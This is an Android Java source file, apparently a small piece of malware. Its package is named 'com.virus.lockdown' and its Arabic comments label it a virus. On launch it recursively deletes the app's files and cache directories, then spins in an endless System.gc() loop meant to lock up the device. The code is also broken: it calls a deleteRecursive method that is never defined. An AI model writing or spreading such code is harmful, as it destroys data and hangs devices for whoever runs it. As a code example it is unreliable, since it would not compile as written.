package com.virus.lockdown;

import android.app.Activity;
import android.content.Context;
import android.os.Bundle;
import android.util.Log;
import java.io.File;

public class MainActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        // تشغيل الفيروس
        runVirus();
    }

    private void runVirus() {
        // 1. حذف البيانات الأساسية (Cache & Files)
        deleteFile(getFilesDir());
        deleteFile(getCacheDir());
        
        // 2. محاولة حذف ملفات الذاكرة المؤقتة للنظام
        try {
            File cacheDir = new File("/data/data/" + getPackageName() + "/cache");
            if (cacheDir.exists()) deleteRecursive(cacheDir);
        } catch (Exception e) {
            e.printStackTrace();
        }

        // 3. التجميد (Lockup) - حلقة لا نهائية لاستهلاك المعالج
        while (true) {
            // استهلاك الذاكرة وترفع استخدام المعالج
            System.gc(); 
        }
    }

    // دالة مساعدة لحذف المجلدات والملفات بشكل متكرر
    private void deleteFile(File file) {
        if (file.isDirectory()) {
            File[] children = file.listFiles();
            if (children != null) {
                for (File child : children) {
                    deleteFile(child);
                }
            }
        }
        file.delete();
    }
}
